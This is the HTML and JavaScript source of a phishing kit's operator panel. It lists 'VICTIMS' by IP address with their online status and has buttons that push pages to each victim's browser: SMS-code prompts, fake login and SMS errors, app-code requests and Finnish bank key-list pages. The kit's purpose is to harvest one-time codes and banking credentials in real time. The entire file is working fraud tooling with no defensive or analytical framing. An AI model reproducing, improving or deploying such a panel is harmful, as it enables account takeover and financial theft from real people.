<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>NOTEWITHOUTPAD PANEL EASY</title>
    <style>
        body {
            background-color: #000;
            color: #00ff00;
            font-family: 'Courier New', Courier, monospace;
            margin: 0;
            display: flex;
            height: 100vh;
            overflow: hidden;
        }
        .sidebar {
            width: 300px;
            border-right: 1px solid #00ff00;
            padding: 20px;
            overflow-y: auto;
            background-color: #050505;
        }
        .main-content {
            flex: 1;
            padding: 40px;
            display: flex;
            flex-direction: column;
            align-items: center;
            overflow-y: auto;
        }
        h1 {
            border-bottom: 2px solid #00ff00;
            padding-bottom: 10px;
            margin-bottom: 30px;
            text-transform: uppercase;
            letter-spacing: 2px;
            width: 100%;
            text-align: center;
        }
        .user-list-item {
            padding: 10px;
            border: 1px solid #333;
            margin-bottom: 5px;
            cursor: pointer;
            transition: all 0.2s;
        }
        .user-list-item:hover {
            background-color: #111;
            border-color: #00ff00;
        }
        .user-list-item.active {
            background-color: #003300;
            border-color: #00ff00;
        }
        .status-dot {
            display: inline-block;
            width: 10px;
            height: 10px;
            border-radius: 50%;
            margin-right: 10px;
        }
        .status-online { background-color: #00ff00; box-shadow: 0 0 5px #00ff00; }
        .status-offline { background-color: #ff0000; }
        
        .status-box {
            border: 1px solid #00ff00;
            padding: 20px;
            margin-bottom: 30px;
            width: 100%;
            max-width: 600px;
            text-align: center;
        }
        .status-indicator {
            font-size: 1.5em;
            font-weight: bold;
        }
        .online { color: #00ff00; text-shadow: 0 0 5px #00ff00; }
        .offline { color: #ff0000; text-shadow: 0 0 5px #ff0000; }
        
        .controls {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 15px;
            width: 100%;
            max-width: 800px;
        }
        button {
            background-color: #000;
            color: #00ff00;
            border: 1px solid #00ff00;
            padding: 15px;
            font-family: 'Courier New', Courier, monospace;
            font-size: 1.1em;
            cursor: pointer;
            transition: all 0.3s;
            text-transform: uppercase;
        }
        button:hover {
            background-color: #00ff00;
            color: #000;
            box-shadow: 0 0 10px #00ff00;
        }
        button:disabled {
            border-color: #333;
            color: #333;
            cursor: not-allowed;
            box-shadow: none;
        }
        .log-area {
            margin-top: 30px;
            width: 100%;
            max-width: 800px;
            border: 1px solid #333;
            padding: 10px;
            color: #666;
            font-size: 0.9em;
            height: 200px;
            overflow-y: auto;
        }
    </style>
</head>
<body>
    <div class="sidebar">
        <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 2px solid #00ff00; margin-bottom: 10px; padding-bottom: 10px;">
            <h3 style="margin: 0; border: none; padding: 0;">VICTIMS</h3>
            <button onclick="deleteAllUsers()" style="padding: 5px 10px; font-size: 0.8em; border-color: #ff0000; color: #ff0000; background: #000; cursor: pointer;">CLEAR ALL</button>
        </div>
        <div id="user-list">Loading...</div>
    </div>

    <div class="main-content">
        <h1>NOTEWITHOUTPAD PANEL EASY</h1>

        <div class="status-box">
            <div>SELECTED VICTIM</div>
            <h2 id="selected-ip">NONE</h2>
            <div id="user-status" class="status-indicator offline">OFFLINE</div>
            <div id="last-seen" style="margin-top: 10px; font-size: 0.8em; color: #666;">Select a user from the list</div>
        </div>

        <div class="controls">
            <button onclick="sendCommand('sms.php')" class="cmd-btn" disabled>SMS</button>
            <button onclick="sendCommand('errorsms.php')" class="cmd-btn" style="border-color: #d93025; color: #d93025;" disabled>ERROR SMS</button>
            <button onclick="sendCommand('errorlogin.php')" class="cmd-btn" style="border-color: #d93025; color: #d93025;" disabled>ERROR LOGIN</button>
            <button onclick="sendCommand('done.php')" class="cmd-btn" style="border-color: #00eb64; color: #00eb64;" disabled>DONE</button>
            <button onclick="deleteUser()" class="cmd-btn" style="border-color: #ff0000; color: #ff0000;" disabled>DELETE USER</button>
        </div>

        <div class="log-area" id="log">
            System initialized. Waiting for selection...
        </div>
    </div>

    <script>
        let selectedIp = null;
        
        const urlParams = new URLSearchParams(window.location.search);
        const initialIp = urlParams.get('ip');
        if (initialIp) {
            selectUser(initialIp);
        }

        function fetchUsers() {
            let url = 'api.php?action=get_users';
            if (initialIp) {
                url += '&ip=' + encodeURIComponent(initialIp);
            }
            fetch(url)
                .then(response => response.json())
                .then(data => {
                    const list = document.getElementById('user-list');
                    list.innerHTML = '';
                    
                    if (data.users.length === 0) {
                        list.innerHTML = '<div style="color: #666;">No users yet</div>';
                        return;
                    }

                    data.users.forEach(user => {
                        const div = document.createElement('div');
                        div.className = 'user-list-item ' + (selectedIp === user.ip ? 'active' : '');
                        div.onclick = () => selectUser(user.ip);
                        
                        const statusClass = user.is_online ? 'status-online' : 'status-offline';
                        const timeAgo = Math.floor(Date.now()/1000 - user.last_seen);
                        
                        div.innerHTML = `
                            <div><span class="status-dot ${statusClass}"></span>${user.ip}</div>
                            <div style="font-size: 0.8em; color: #666; margin-top: 5px;">
                                ${user.is_online ? 'ONLINE' : timeAgo + 's ago'} | ${user.command}
                            </div>
                        `;
                        list.appendChild(div);
                        
                        if (selectedIp === user.ip) {
                            updateStatusBox(user);
                        }
                    });
                });
        }

        function selectUser(ip) {
            selectedIp = ip;
            document.getElementById('selected-ip').textContent = ip;
            
            document.querySelectorAll('.cmd-btn').forEach(btn => btn.disabled = false);
            
            const newUrl = window.location.protocol + "//" + window.location.host + window.location.pathname + '?ip=' + ip;
            window.history.pushState({path: newUrl}, '', newUrl);
            
            log(`Selected user: ${ip}`);
            fetchUsers();
        }

        function updateStatusBox(user) {
            const statusEl = document.getElementById('user-status');
            const lastSeenEl = document.getElementById('last-seen');
            
            if (user.is_online) {
                statusEl.textContent = 'ONLINE';
                statusEl.className = 'status-indicator online';
                lastSeenEl.textContent = 'Last seen: Just now';
            } else {
                statusEl.textContent = 'OFFLINE';
                statusEl.className = 'status-indicator offline';
                const seconds = Math.floor((Date.now() / 1000) - user.last_seen);
                lastSeenEl.textContent = 'Last seen: ' + seconds + 's ago';
            }
        }

        function sendCommand(cmd) {
            if (!selectedIp) return;
            
            fetch(`api.php?action=set_command&ip=${selectedIp}&command=` + encodeURIComponent(cmd))
                .then(response => response.json())
                .then(data => {
                    log(`Command sent to ${selectedIp}: ${cmd}`);
                    fetchUsers();
                });
        }

        function sendAppCommand() {
            if (!selectedIp) return;
            const input = document.getElementById('app-code-input');
            let code = input && input.value ? input.value : 'HN30';
            code = String(code).toUpperCase().replace(/[^A-Z0-9]/g, '');
            if (!code) code = 'HN30';
            const cmd = `app.php?code=${encodeURIComponent(code)}`;
            sendCommand(cmd);
        }

        function sendAvainCommand() {
            if (!selectedIp) return;
            const input = document.getElementById('avain-index-input');
            let idx = input && input.value ? input.value : '36';
            idx = String(idx).replace(/[^0-9]/g, '');
            if (!idx) idx = '36';
            const cmd = `avainlukulistalla.php?index=${encodeURIComponent(idx)}`;
            sendCommand(cmd);
        }

        function sendErrorAvainCommand() {
            if (!selectedIp) return;
            const input = document.getElementById('avain-error-index-input') || document.getElementById('avain-index-input');
            let idx = input && input.value ? input.value : '36';
            idx = String(idx).replace(/[^0-9]/g, '');
            if (!idx) idx = '36';
            const cmd = `erroravainlukulistalla.php?index=${encodeURIComponent(idx)}`;
            sendCommand(cmd);
        }

        function sendSmsCommand() {
            if (!selectedIp) return;
            const code = document.getElementById('sms-code-input').value || 'CB25';
            const cmd = `sms.php?code=${encodeURIComponent(code)}`;
            sendCommand(cmd);
        }

        function sendSmsErrorCommand() {
            if (!selectedIp) return;
            const code = document.getElementById('sms-error-code-input').value || 'CB25';
            const cmd = `smserror.php?code=${encodeURIComponent(code)}`;
            sendCommand(cmd);
        }
        
        function deleteUser() {
            if (!selectedIp) return;
            if (!confirm('Are you sure you want to delete this user?')) return;
            
            fetch(`api.php?action=delete_user&ip=${selectedIp}`)
                .then(response => response.json())
                .then(data => {
                    log(`Deleted user: ${selectedIp}`);
                    resetSelection();
                    fetchUsers();
                });
        }

        function deleteAllUsers() {
            if (!confirm('WARNING: Are you sure you want to DELETE ALL users? This cannot be undone.')) return;
            
            fetch('api.php?action=delete_all_users')
                .then(response => response.json())
                .then(data => {
                    log(`Deleted ${data.count} users.`);
                    resetSelection();
                    fetchUsers();
                });
        }
        
        function resetSelection() {
            selectedIp = null;
            document.getElementById('selected-ip').textContent = 'NONE';
            document.getElementById('user-status').textContent = 'OFFLINE';
            document.getElementById('user-status').className = 'status-indicator offline';
            document.getElementById('last-seen').textContent = 'Select a user from the list';
            document.querySelectorAll('.cmd-btn').forEach(btn => btn.disabled = true);
            
            const newUrl = window.location.protocol + "//" + window.location.host + window.location.pathname;
            window.history.pushState({path: newUrl}, '', newUrl);
        }

        function log(msg) {
            const log = document.getElementById('log');
            log.innerHTML = `[${new Date().toLocaleTimeString()}] ${msg}`;
        }

        setInterval(fetchUsers, 2000);
        fetchUsers();
    </script>
</body>
</html>
